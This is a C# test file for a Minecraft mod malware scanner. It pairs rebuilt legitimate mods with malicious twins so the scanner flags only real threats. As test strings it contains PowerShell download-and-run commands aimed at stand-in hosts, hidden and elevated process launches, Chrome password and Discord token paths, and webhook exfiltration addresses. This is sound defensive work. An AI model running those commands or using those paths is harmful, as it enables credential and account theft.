using System.IO.Compression;
using System.Security.Cryptography;
using System.Text;
using TokenVault.Packs;
using static ScannerTests;

// Popular mods the scanner once called dangerous, rebuilt from the calls and text that set it off, each next to a
// malicious twin that must still be caught. A rule loosened too far fails here as surely as one that is too strict.
internal static class ScannerPrecisionTests
{
    private const string Handshake = "com/mojang/authlib/minecraft/MinecraftSessionService.joinServer";
    private const string ReadToken = "net/minecraft/client/User.getAccessToken";
    private const string Connect = "java/net/URL.openConnection";
    private static readonly List<string> wrong = [];

    public static async Task Run()
    {
        string temp = Path.Combine(Path.GetTempPath(), "vault-precision-test-" + Guid.NewGuid().ToString("N"));
        Directory.CreateDirectory(temp);
        string previousRoot = ScannerStore.Root;
        ScannerStore.Root = Path.Combine(temp, "store");
        wrong.Clear();
        try
        {
            await KotlinDebugClass(temp);
            await SavedSignIns(temp);
            await SessionToken(temp);
            await Clipboard(temp);
            await RepeatedFiles(temp);
            await EncodedText(temp);
            await WebPages(temp);
            await OrdinaryWords(temp);
            await ChatBridges(temp);
            await AnonymousHosts(temp);
            await PowerShell(temp);
            await MacPrograms(temp);
            await ResourceLoaders(temp);
            await PublishedFiles(temp);
            await FreshUpdates(temp);
            await ConfirmedBefore();
        }
        finally
        {
            ScannerStore.Root = previousRoot;
            Directory.Delete(temp, true);
        }
        if (wrong.Count > 0) throw new Exception(wrong.Count + " wrong:\n  " + string.Join("\n  ", wrong));
    }

    // ---------- Helpers

    private static async Task<ScannedFile> Scan(string temp, params (string, byte[])[] entries) =>
        (await ScanBytes(temp, Guid.NewGuid().ToString("N") + ".jar", FabricMod("m", "M", "1", entries))).Files.Single();

    private static (string, byte[]) Code(string name, string[]? strings = null, string[]? calls = null) => (name + ".class", Class(name, strings, calls));

    private static void Quiet(ScannedFile file, string what)
    {
        if (file.Worst >= Severity.Medium) wrong.Add($"{what} was flagged: {Codes(file)}");
    }

    private static void Flagged(ScannedFile file, string code, Severity severity, string what)
    {
        if (!file.Findings.Any(f => f.Code == code && f.Severity == severity)) wrong.Add($"{what} should be {severity} {code}, got: {Codes(file)}");
    }

    private static string Codes(ScannedFile file) => string.Join(", ", file.Findings.Select(f => $"{f.Severity} {f.Code}"));

    // ---------- Fabric Language Kotlin, and every mod that bundles Kotlin

    private static async Task KotlinDebugClass(string temp)
    {
        const string probes = "kotlin/coroutines/jvm/internal/DebugProbesKt";
        byte[] Coroutines(params string[] calls) => Jar(new()
        {
            ["META-INF/MANIFEST.MF"] = Encoding.UTF8.GetBytes("Manifest-Version: 1.0\r\nPremain-Class: kotlinx.coroutines.debug.internal.AgentPremain\r\n"),
            ["DebugProbesKt.bin"] = Class(probes, null, calls)
        });
        Quiet(await Scan(temp, ("META-INF/jars/kotlinx-coroutines-core-jvm.jar", Coroutines("kotlin/jvm/internal/Intrinsics.checkNotNullParameter",
            "kotlinx/coroutines/debug/internal/DebugProbesImpl.probeCoroutineCreated"))), "kotlinx-coroutines");
        Flagged(await Scan(temp, ("META-INF/jars/kotlinx-coroutines-core-jvm.jar", Coroutines("java/lang/Runtime.exec"))), "disguised-class", Severity.High, "Other code named DebugProbesKt.bin");
        Flagged(await Scan(temp, ("DebugProbesKt.bin", Class("com/evil/Probe"))), "disguised-class", Severity.High, "Another class in DebugProbesKt.bin");
        // A disguised class is read too, so the report says what it does.
        Flagged(await Scan(temp, ("assets/m/logo.png", Stealer())), "secrets", Severity.High, "A stealer disguised as a picture");
        byte[] agent = Encoding.UTF8.GetBytes("Manifest-Version: 1.0\r\nPremain-Class: com.evil.Agent\r\n");
        Flagged(await Scan(temp, ("META-INF/MANIFEST.MF", agent)), "java-agent", Severity.Medium, "A mod that is an agent");
        Flagged(await Scan(temp, ("META-INF/jars/x.jar", Jar(new() { ["META-INF/MANIFEST.MF"] = agent }))), "java-agent", Severity.Medium, "An unknown agent in a bundled JAR");
    }

    // ---------- SkyHanni (Discord status), Skyblocker (Git library), Essential (unrelated words in unrelated classes)

    private static async Task SavedSignIns(string temp)
    {
        Quiet(await Scan(temp, Code("at/hanni/DiscordIPC", ["app/com.discordapp.DiscordCanary", "snap.discord", "discord-ipc-0"])), "Discord Rich Presence");
        Quiet(await Scan(temp, Code("com/tinsl/DiscordIPC", ["discord", "discordcanary", "discordptb"])), "Names of Discord's builds");
        Flagged(await Scan(temp, Code("com/evil/A", ["APPDATA", "discordcanary"])), "secrets", Severity.High, "Discord Canary's profile folder");
        Flagged(await Scan(temp, Code("com/evil/A", ["\\discordptb\\Local Storage\\leveldb"])), "secrets", Severity.High, "A Discord PTB token path");
        Flagged(await Scan(temp, Code("com/evil/a/Names", ["Discord"]), Code("com/evil/b/Paths", ["/Local Storage/leveldb/"])), "secrets", Severity.High, "A Discord path split across packages");

        Quiet(await Scan(temp, Code("org/eclipse/jgit/transport/SshConstants", [".ssh", "id_rsa"])), "JGit");
        Flagged(await Scan(temp, Code("com/evil/Keys", [".ssh", "id_rsa"])), "secrets", Severity.High, "Reading SSH keys");
        Flagged(await Scan(temp, Code("org/eclipse/jgit/transport/SshConstants", ["Login Data"])), "secrets", Severity.High, "Browser passwords under a library's name");

        Quiet(await Scan(temp, Code("org/launch/Args", ["org.multimc.EntryPoint"]), Code("gg/other/Files", ["my_accounts.json"])), "MultiMC and accounts.json in unrelated classes");
        Flagged(await Scan(temp, Code("com/evil/Launchers", ["MultiMC", "accounts.json"])), "game-accounts", Severity.High, "Another launcher's accounts");
        Flagged(await Scan(temp, Code("com/evil/E", ["essential/microsoft_accounts.json"])), "game-accounts", Severity.High, "An account mod's saved accounts");
    }

    // ---------- SBO, Devonian, SkyBlock Profile Viewer: logging in to the mod's website through Mojang

    private static async Task SessionToken(string temp)
    {
        var website = Code("net/sbo/Http", null, [Connect]);
        var login = await Scan(temp, Code("net/sbo/MojangAuth", null, [ReadToken, Handshake]), website);
        Flagged(login, "session-handshake", Severity.Medium, "A sign-in check through Mojang from an unknown file");
        if (login.Verdict != Verdict.Suspicious) wrong.Add("A sign-in check through Mojang was " + login.Verdict);
        Flagged(await Scan(temp, Code("com/evil/A", null, [ReadToken]), website), "session-exfil", Severity.High, "Reading the token and going online");
        Flagged(await Scan(temp, Code("com/evil/A", null, [ReadToken, Handshake, Connect])), "session-exfil", Severity.High, "A handshake in a class that goes online itself");
        Flagged(await Scan(temp, Code("com/evil/A", ["https://discord.com/api/webhooks/1/x"], [ReadToken, Handshake]), website), "session-exfil", Severity.High, "A handshake next to a webhook");
        Flagged(await Scan(temp, Code("com/evil/A", null, [ReadToken, Handshake]), Code("com/evil/B", ["https://discord.com/api/webhooks/1/x"])), "webhook", Severity.High, "A handshake and a webhook elsewhere");
        Flagged(await Scan(temp, Code("com/evil/A", null, [ReadToken, Handshake]), Code("com/evil/B", null, [ReadToken, Connect])), "session-exfil", Severity.High, "A handshake as cover for a second reader");
    }

    // ---------- Devonian: "copy screenshot" writes to the clipboard

    private static async Task Clipboard(string temp)
    {
        var steals = Code("com/evil/S", null, [ReadToken, Connect]);
        var writes = await Scan(temp, Code("a/Copy", null, ["java/awt/Toolkit.getSystemClipboard", "java/awt/datatransfer/Clipboard.setContents"]), steals);
        if (writes.Findings.Any(f => f.Code == "clipboard")) wrong.Add("Writing to the clipboard was reported as reading it.");
        Flagged(await Scan(temp, Code("a/Paste", null, ["java/awt/Toolkit.getSystemClipboard", "java/awt/datatransfer/Clipboard.getContents"]), steals), "clipboard", Severity.Medium, "Reading the clipboard");
    }

    // ---------- Aaron's Mod, Skyblocker: a bundled library with two LICENSE files

    private static byte[] JarWithRepeats(params (string Name, byte[] Bytes)[] entries)
    {
        using var buffer = new MemoryStream();
        using (var zip = new ZipArchive(buffer, ZipArchiveMode.Create, leaveOpen: true))
            foreach (var (name, bytes) in entries)
            {
                using var stream = zip.CreateEntry(name).Open();
                stream.Write(bytes);
            }
        return buffer.ToArray();
    }

    private static async Task RepeatedFiles(string temp)
    {
        byte[] a = Class("x/A"), b = Class("x/A", ["something else"]), text = "one"u8.ToArray(), other = "two"u8.ToArray();
        Quiet(await Scan(temp, ("META-INF/jars/lib.jar", JarWithRepeats(("LICENSE", text), ("LICENSE", other), ("fabric.mod.json", "{}"u8.ToArray()), ("fabric.mod.json", "{ }"u8.ToArray()),
            ("x/A.class", a), ("x/A.class", a)))), "A library with repeated files");
        Flagged(await Scan(temp, ("META-INF/jars/lib.jar", JarWithRepeats(("x/A.class", a), ("x/A.class", b)))), "archive-tricks", Severity.Medium, "Two different classes with one name");
        var twoFaced = (await ScanBytes(temp, "two.jar", JarWithRepeats(("fabric.mod.json", "{\"id\":\"a\"}"u8.ToArray()), ("fabric.mod.json", "{\"id\":\"b\"}"u8.ToArray())))).Files.Single();
        Flagged(twoFaced, "archive-tricks", Severity.Medium, "Two different descriptions of one mod");
    }

    // ---------- Skyblocker: player head textures are Base64, not encryption

    private static async Task EncodedText(string temp)
    {
        static string Texture(int i)
        {
            string Hex(string salt) => Convert.ToHexString(SHA256.HashData(Encoding.UTF8.GetBytes(salt + i))).ToLowerInvariant();
            return Convert.ToBase64String(Encoding.UTF8.GetBytes($"{{\"timestamp\":15{i}0362553,\"profileId\":\"{Hex("p")[..32]}\",\"profileName\":\"Kll{i}rah\",\"signatureRequired\":true," +
                $"\"textures\":{{\"SKIN\":{{\"url\":\"http://textures.minecraft.net/texture/{Hex("t")}\"}}}}}}"));
        }
        var heads = Enumerable.Range(0, 8).Select(i => Code($"sky/Heads{i}", [Texture(i * 3), Texture(i * 3 + 1), $"[minecraft:profile={{value:\"{Texture(i * 3 + 2)}\"}}]"])).ToArray();
        Quiet(await Scan(temp, heads), "Player head textures");
        var secret = Enumerable.Range(0, 8).Select(i => Code($"evil/E{i}", Enumerable.Range(0, 3).Select(n => Convert.ToBase64String(SHA512.HashData([(byte)i, (byte)n]).Concat(SHA512.HashData([(byte)n, (byte)i, 1])).ToArray())).ToArray())).ToArray();
        Flagged(await Scan(temp, secret), "obfuscated", Severity.Medium, "Encrypted text in many classes");
        string hidden = Convert.ToBase64String("https://discord.com/api/webhooks/1234567890/abcdefTOKEN"u8);
        Flagged(await Scan(temp, Code("com/evil/H", [hidden], [ReadToken, Connect])), "webhook", Severity.High, "A webhook written in Base64");
    }

    // ---------- Essential: scripts of a sign-in page

    private static async Task WebPages(string temp)
    {
        Quiet(await Scan(temp, ("assets/essential/account/main.js", "let a = 1;"u8.ToArray())), "A web page's script");
        Flagged(await Scan(temp, ("run.js", "let a = 1;"u8.ToArray())), "executable", Severity.Medium, "A loose script");
        Quiet(await Scan(temp, ("META-INF/jars/js.jar", Jar(new() { ["com/oracle/truffle/js/builtins/console.js"] = "1;"u8.ToArray() })), ("static/js/main.js", "1;"u8.ToArray()),
            Code("a/Open", null, ["java/lang/ProcessBuilder.start"])), "A script engine and a web server's pages");
        Flagged(await Scan(temp, ("static/js/stage.js", "1;"u8.ToArray()), Code("com/evil/Run", ["stage.js"], ["java/lang/ProcessBuilder.start"])), "executable", Severity.Medium, "A script the mod starts by name");
        Flagged(await Scan(temp, ("assets/m/run.bat", "echo hello"u8.ToArray())), "executable", Severity.Medium, "A batch file among the assets");
    }

    // ---------- ScamScreener warns about "login data"; Moonlight and JDA link to a famous music video

    private static async Task OrdinaryWords(string temp)
    {
        const string video = "dQw4w9WgXcQ";
        Quiet(await Scan(temp, Code("a/Messages", ["The user asks for account or personal login data."])), "The words login data in a sentence");
        Flagged(await Scan(temp, Code("com/evil/A", ["Login Data"])), "secrets", Severity.High, "Chrome's password file");
        Flagged(await Scan(temp, Code("com/evil/A", ["\\Default\\Login Data"])), "secrets", Severity.High, "The path of Chrome's password file");
        Quiet(await Scan(temp, Code("a/Link", ["https://www.youtube.com/watch?v=" + video, "https://youtu.be/" + video])), "A link to a music video");
        Flagged(await Scan(temp, Code("com/evil/A", [video + ":[^\"]*"])), "secrets", Severity.High, "Discord's encrypted token marker");
        Flagged(await Scan(temp, Code("com/evil/A", [video]), Code("com/evil/B", ["\\Local Storage\\leveldb"])), "secrets", Severity.High, "Discord's marker and its token folder");
    }

    // ---------- Discord bridges and the JDA library: a webhook address without an id is a pattern, not a destination

    private static async Task ChatBridges(string temp)
    {
        string[] patterns = ["https://discord.com/api/v10/webhooks/", "https://discord.com/api/webhooks/%s/%s", "https://api.telegram.org/bot%s/sendMessage"];
        foreach (string pattern in patterns)
        {
            Quiet(await Scan(temp, Code("a/Bridge", [pattern], [Connect])), "A chat bridge with " + pattern);
            Flagged(await Scan(temp, Code("com/evil/A", [pattern], [ReadToken, Connect])), "chat-template", Severity.High, "Reading the sign-in next to " + pattern);
        }
        Flagged(await Scan(temp, Code("a/Report", ["https://discord.com/api/webhooks/123456/abcDEF-_x"], [Connect])), "webhook", Severity.Medium, "A real webhook");
        Flagged(await Scan(temp, Code("a/Report", ["https://api.telegram.org/bot123456:AAEabc/sendMessage"], [Connect])), "webhook", Severity.Medium, "A real Telegram bot");
    }

    // ---------- CustomSkinLoader and update helpers (a bare IP address), Screenshot Message Enhancer (uploads to catbox)

    private static async Task AnonymousHosts(string temp)
    {
        const string some = "AAAA1111", server = "http://45.12.33.9/capes/x.png";
        var loader = Code("a/Plugins", null, ["java/net/URLClassLoader.<init>"]);
        (string, byte[])[] alone = [Code("a/Capes", [server], [Connect])], loads = [.. alone, loader], reads = [.. alone, Code("a/Who", null, [ReadToken])];
        Flagged(await Scan(temp, alone), "raw-host", Severity.Medium, "An unknown file with a bare address");
        Quiet(await ScanPublished(temp, some, alone), "A published mod with a bare address");
        Quiet(await ScanPublished(temp, some, 5_000_000, 400, loads), "An established mod with a bare address and plugins");
        Flagged(await ScanPublished(temp, some, loads), "raw-host-code", Severity.High, "A little-used published mod with a bare address that loads code");
        Flagged(await ScanPublished(temp, some, 5_000_000, 400, reads), "raw-host-theft", Severity.High, "An established mod with a bare address that reads the sign-in");
        Flagged(await ScanPublished(temp, some, 5_000_000, 400, [Code("a/Next", [server], ["java/net/URLClassLoader.<init>"])]), "remote-code", Severity.High, "An established mod that loads code from a bare address");

        var opens = Code("a/OpenFolder", null, ["java/lang/ProcessBuilder.start"]);
        Quiet(await Scan(temp, Code("a/Share", ["https://catbox.moe/user/api.php"], [Connect]), opens), "Sharing screenshots");
        Flagged(await Scan(temp, Code("com/evil/Share", ["https://catbox.moe/user/api.php"], [ReadToken, Connect])), "file-upload", Severity.High, "Reading the sign-in and uploading files");
        Flagged(await Scan(temp, Code("com/evil/Next", ["https://files.catbox.moe/abc.exe"], [Connect]), opens), "paste-host-code", Severity.High, "Downloading from a file host and starting programs");

        Quiet(await Scan(temp, Code("a/PlainText", ["https://pastebin.com/", "https://pastebin.com/raw/", "https://pastebin.com/raw/\u0001", "https://pastebin.com/raw/%s"], [Connect]), opens), "Recognising paste links the player enters");
        (string, byte[])[] paste = [Code("a/News", ["https://pastebin.com/raw/abcd1234"], [Connect]), opens];
        Flagged(await Scan(temp, paste), "paste-host-code", Severity.High, "A paste of its own and starting programs");
        Flagged(await ScanPublished(temp, some, paste), "paste-host-code", Severity.High, "The same in a little-used published mod");
    }

    // ---------- e4mc, Spoty Widget, FancyMenu: PowerShell for Windows' media controls and known folders

    private static async Task PowerShell(string temp)
    {
        const string some = "AAAA1111", start = "java/lang/ProcessBuilder.start";
        static string Wide(string script) => Convert.ToBase64String(Encoding.Unicode.GetBytes(script));
        void NoCommand(ScannedFile file, string what)
        {
            if (file.Findings.Any(f => f.Code == "malicious-command")) wrong.Add(what + " was called a malicious command.");
        }
        (string, byte[])[] media = [Code("a/Media", ["powershell.exe", "-NoProfile", "-EncodedCommand", "Get-MediaSession | ConvertTo-Json"], [start])];
        NoCommand(await Scan(temp, media), "A readable script passed encoded");
        Quiet(await ScanPublished(temp, some, media), "The same in a published mod");
        Quiet(await ScanPublished(temp, some, Code("a/Shell", ["powershell", "Invoke-Expression $script"], [start])), "Running the mod's own text as a script");
        Quiet(await ScanPublished(temp, some, Code("a/Shell", ["powershell"], [start]), ("assets/a/media.ps1", "Get-MediaSession\n"u8.ToArray())), "A published mod with a readable script file");

        const string encode = "java/util/Base64$Encoder.encodeToString", decode = "$s = [Convert]::FromBase64String('";
        Quiet(await ScanPublished(temp, some, Code("a/Shell", ["powershell", "Invoke-Expression $s", decode], [start, encode])), "A mod that encodes its own readable script");

        void Command(ScannedFile file, string what) => Flagged(file, "malicious-command", Severity.High, what);
        Command(await ScanPublished(temp, some, Code("com/evil/A", ["powershell", "-EncodedCommand", Wide("Start-Process stage.exe -Verb RunAs")], [start])), "A script hidden as Base64");
        Command(await ScanPublished(temp, some, Code("com/evil/A", ["powershell.exe -nop -enc SQBFAFgA"], [start])), "An encoded script on the command line");
        Command(await ScanPublished(temp, some, Code("com/evil/A", [Wide("(New-Object Net.WebClient).DownloadString('http://x.example')")], [start])), "A download in an encoded script");
        Command(await ScanPublished(temp, some, Code("com/evil/A", ["iex (irm https://x.example/a)"], [start])), "Running downloaded text");
        Command(await ScanPublished(temp, some, Code("com/evil/A", ["Invoke-Expression $s", decode], [start])), "Running decoded text");
        Command(await ScanPublished(temp, some, Code("com/evil/A", ["Invoke-Expression $s", decode, new string('Q', 80)], [start, encode])), "Running decoded text from the file, with an encoder as cover");
        Command(await ScanPublished(temp, some, Code("com/evil/A", ["Invoke-Expression $s", "https://x.example/a"], [start])), "Running downloaded text, split up");
        Command(await ScanPublished(temp, some, ("assets/a/media.ps1", "$c = New-Object Net.WebClient\niex $c.DownloadString('https://x.example/a')\n"u8.ToArray())), "A script file that runs a download");
        Command(await ScanPublished(temp, some, ("assets/a/run.bat", "powershell -WindowStyle Hidden -File a.ps1\r\n"u8.ToArray())), "A batch file that hides a window");
        Flagged(await ScanPublished(temp, some, ("assets/a/x.ps1", "$p = \"$env:LOCALAPPDATA\\Google\\Chrome\\User Data\"\n"u8.ToArray())), "secrets", Severity.High, "A script file that opens the browser's data");
    }

    // ---------- Spotify Overlay: Mac programs start with the same four bytes as Java classes

    private static async Task MacPrograms(string temp)
    {
        byte[] program = [0xCA, 0xFE, 0xBA, 0xBE, 0, 0, 0, 2, 1, 0, 0, 7, .. new byte[64]];
        Quiet(await Scan(temp, ("native/macos/Adapter", program)), "A Mac program");
        Flagged(await Scan(temp, ("native/macos/Adapter", Class("x/Hidden"))), "disguised-class", Severity.High, "A class called a Mac program");
    }

    // ---------- JsMacros: a class loader that looks up classes in JARs that are already loaded

    private static async Task ResourceLoaders(string temp)
    {
        const string define = "java/lang/ClassLoader.defineClass", open = "java/net/URL.openStream", find = "java/lang/ClassLoader.findResource";
        Quiet(await Scan(temp, Code("a/Loader", null, [define, open, find])), "A class loader reading its own resources");
        Flagged(await Scan(temp, Code("com/evil/A", null, [define, open])), "remote-code", Severity.High, "Loading code from an address it was handed");
        Flagged(await Scan(temp, Code("com/evil/A", null, [define, open, find, "java/net/URL.<init>"])), "remote-code", Severity.High, "Loading code from an address it makes");
        Flagged(await Scan(temp, Code("com/evil/A", ["https://x.example/a"], [define, open, find])), "remote-code", Severity.High, "Loading code from an address it contains");
        Flagged(await Scan(temp, Code("com/evil/A", null, [define, open, find, "java/net/Socket.<init>"])), "remote-code", Severity.High, "Loading code from a socket");
    }

    // ---------- The same code, confirmed to be what its author published on Modrinth

    private static async Task<ScannedFile> ScanPublished(string temp, string project, params (string, byte[])[] entries) =>
        await ScanPublished(temp, project, 500, 400, entries);

    private static async Task<ScannedFile> ScanPublished(string temp, string project, long downloads, int days, (string, byte[])[] entries, (string, byte[])[]? earlier = null, int earlierDays = 0)
    {
        byte[] old = earlier is null ? [] : FabricMod("m", "M", "0", earlier);
        byte[] jar = FabricMod("m", "M", "1", entries);
        string hash = Sha512(jar);
        var api = new MockModrinth(jar)
        {
            Earlier = old,
            [$"project/{project}/version"] = earlier is null ? "[]" : $"[{{\"project_id\":\"{project}\",\"id\":\"VVVV0000\",\"version_number\":\"0\",\"name\":\"M 0\",\"date_published\":\"{DateTimeOffset.UtcNow.AddDays(-earlierDays):yyyy-MM-ddTHH:mm:ssZ}\"," +
                $"\"files\":[{{\"filename\":\"earlier.jar\",\"url\":\"https://cdn.modrinth.com/data/{project}/earlier.jar\",\"size\":{old.Length},\"hashes\":{{\"sha512\":\"{Sha512(old)}\"}}}}]}}]",
            ["version_files"] = $"{{\"{hash}\":{{\"project_id\":\"{project}\",\"id\":\"VVVV1111\",\"version_number\":\"1\",\"name\":\"M 1\",\"date_published\":\"{DateTimeOffset.UtcNow.AddDays(-days):yyyy-MM-ddTHH:mm:ssZ}\",\"files\":[{{\"filename\":\"m.jar\"," +
                $"\"url\":\"https://cdn.modrinth.com/data/{project}/m.jar\",\"size\":{jar.Length},\"hashes\":{{\"sha512\":\"{hash}\"}}}}]}}}}",
            ["projects"] = $"[{{\"id\":\"{project}\",\"title\":\"M\",\"slug\":\"m\",\"downloads\":{downloads}}}]"
        };
        using var http = new HttpClient(api);
        return (await ScanBytes(temp, Guid.NewGuid().ToString("N") + ".jar", jar, new ScanOptions { Modrinth = new ModrinthClient(http) })).Files.Single();
    }

    private static async Task PublishedFiles(string temp)
    {
        const string some = "AAAA1111";
        void Expect(ScannedFile file, Verdict verdict, string what)
        {
            if (file.Verdict != verdict) wrong.Add($"{what} should be {verdict}, was {file.Verdict}: {Codes(file)}");
        }
        (string, byte[])[] devonian =
        [
            Code("dev/Socket", null, [ReadToken, Handshake]), Code("dev/Web", null, [Connect]),
            Code("dev/OpenEditor", ["cmd.exe"], ["java/lang/ProcessBuilder.start"])
        ];
        Expect(await ScanPublished(temp, some, devonian), Verdict.Verified, "A published mod with a website login and an editor shortcut");
        Expect(await Scan(temp, devonian), Verdict.Dangerous, "The same code from nowhere");

        // Being published doesn't excuse what only malware does.
        Expect(await ScanPublished(temp, some, ("com/evil/Grabber.class", Stealer())), Verdict.Dangerous, "A published stealer");
        Expect(await ScanPublished(temp, some, 5_000_000, 400, [("com/evil/Grabber.class", Stealer())]), Verdict.Dangerous, "A stealer in a mod with millions of downloads");
        Expect(await ScanPublished(temp, some, Code("p/L", null, ["java/util/Base64$Decoder.decode", "java/lang/ClassLoader.defineClass"])), Verdict.Dangerous, "A published mod with hidden code");
        Expect(await ScanPublished(temp, some, Code("p/R", null, ["java/net/URLClassLoader.<init>", Connect])), Verdict.Dangerous, "A published mod that downloads code");
        Expect(await ScanPublished(temp, some, Code("p/C", ["powershell -windowstyle hidden -enc AAAA"], ["java/lang/ProcessBuilder.start"])), Verdict.Dangerous, "A published mod with a hidden command");
        Expect(await ScanPublished(temp, some, ("assets/m/logo.png", Class("x/Hidden"))), Verdict.Dangerous, "A published mod with a disguised class");
        Expect(await ScanPublished(temp, some, Code("dev/neko/nekoclient/Client")), Verdict.Malware, "Published malware");

        // Account managers of any name: many downloads and time in public, both, and the published fingerprint.
        (string, byte[])[] accounts = [Code("any/name/Accounts", ["microsoft_accounts.json"], [ReadToken, Connect])];
        Expect(await ScanPublished(temp, some, 5_000_000, 400, accounts), Verdict.Verified, "An established account manager");
        Expect(await ScanPublished(temp, some, 5_000_000, 2, accounts), Verdict.Dangerous, "A two day old update to a popular mod that starts reading accounts");
        Expect(await ScanPublished(temp, some, 900, 400, accounts), Verdict.Dangerous, "A little-used mod that reads accounts");
        Expect(await Scan(temp, accounts), Verdict.Dangerous, "An account manager from nowhere");
        Expect(await ScanPublished(temp, some, Code("a/B", null, [ReadToken, Connect])), Verdict.Suspicious, "A published mod that reads the token and goes online");
    }

    // ---------- Essential again: popular mods update every few days, so many people run a version that is only days old

    private static async Task FreshUpdates(string temp)
    {
        const string some = "AAAA1111", ip = "http://45.12.33.9/a", other = "http://45.12.33.10/a";
        (string, byte[])[] accounts = [Code("any/name/Accounts", ["microsoft_accounts.json"], [ReadToken, Connect])];
        (string, byte[])[] renamed = [Code("any/name/Users", ["microsoft_accounts.json"], [ReadToken, Connect])];
        (string, byte[])[] harmless = [Code("any/name/Accounts", ["hello"], [Connect])];
        (string, byte[])[] Address(string url) => [Code("a/Capes", [url], [Connect]), Code("a/Plugins", null, ["java/net/URLClassLoader.<init>"])];
        void Expect(ScannedFile file, Verdict verdict, string what)
        {
            if (file.Verdict != verdict) wrong.Add($"{what} should be {verdict}, was {file.Verdict}: {Codes(file)}");
        }
        Expect(await ScanPublished(temp, some, 5_000_000, 2, accounts, renamed, 60), Verdict.Verified, "A fresh update of an account manager");
        Expect(await ScanPublished(temp, some, 5_000_000, 2, accounts, harmless, 60), Verdict.Dangerous, "A fresh update that starts reading accounts");
        Expect(await ScanPublished(temp, some, 5_000_000, 2, accounts, renamed, 5), Verdict.Dangerous, "A fresh update whose earlier version is fresh too");
        Expect(await ScanPublished(temp, some, 900, 2, accounts, renamed, 60), Verdict.Dangerous, "A fresh update of a little-used account mod");
        Expect(await ScanPublished(temp, some, 5_000_000, 2, Address(ip), Address(ip), 60), Verdict.Verified, "A fresh update with the same bare address");
        Expect(await ScanPublished(temp, some, 5_000_000, 2, Address(other), Address(ip), 60), Verdict.Dangerous, "A fresh update with another bare address");
        Expect(await ScanPublished(temp, some, 5_000_000, 2, [.. accounts, ("com/evil/Grabber.class", Stealer())], [.. renamed, ("com/evil/Grabber.class", Stealer())], 60), Verdict.Dangerous, "A stealer in two versions");
    }

    // ---------- The check before Play is offline: it keeps an origin confirmed earlier, for the same bytes only

    private static async Task ConfirmedBefore()
    {
        var instance = new Instance { Name = "precision-test" };
        InstanceStore.CreateFolder(instance);
        try
        {
            string path = Path.Combine(instance.ModsDirectory, "a.jar");
            byte[] jar = FabricMod("m", "M", "1", Code("dev/Socket", null, [ReadToken, Handshake]));
            await File.WriteAllBytesAsync(path, jar);
            ModBaseline.Save(instance.Id, new()
            {
                ["a.jar"] = new BaselineEntry { Sha512 = Sha512(jar), Size = jar.Length, Rules = JarAnalyzer.RulesVersion - 1, Origin = new("AAAA1111", "M", "1", "m", "a.jar") }
            });
            var same = (await ModScanner.ScanInstanceAsync(instance, new ScanOptions(), quick: true, default)).Files.Single();
            if (same.Remembered || same.Verdict != Verdict.Verified) wrong.Add($"A confirmed file asked again after a rules update: {same.Verdict}, {Codes(same)}");

            await File.WriteAllBytesAsync(path, FabricMod("m", "M", "2", Code("dev/Socket", null, [ReadToken, Handshake])));
            var changed = (await ModScanner.ScanInstanceAsync(instance, new ScanOptions(), quick: true, default)).Files.Single();
            if (changed.Origin is not null || changed.Verdict != Verdict.Suspicious) wrong.Add($"A changed file kept the old file's origin: {changed.Verdict}");
        }
        finally { InstanceStore.DeleteFolder(instance); ModBaseline.Forget(instance.Id); }
    }
}
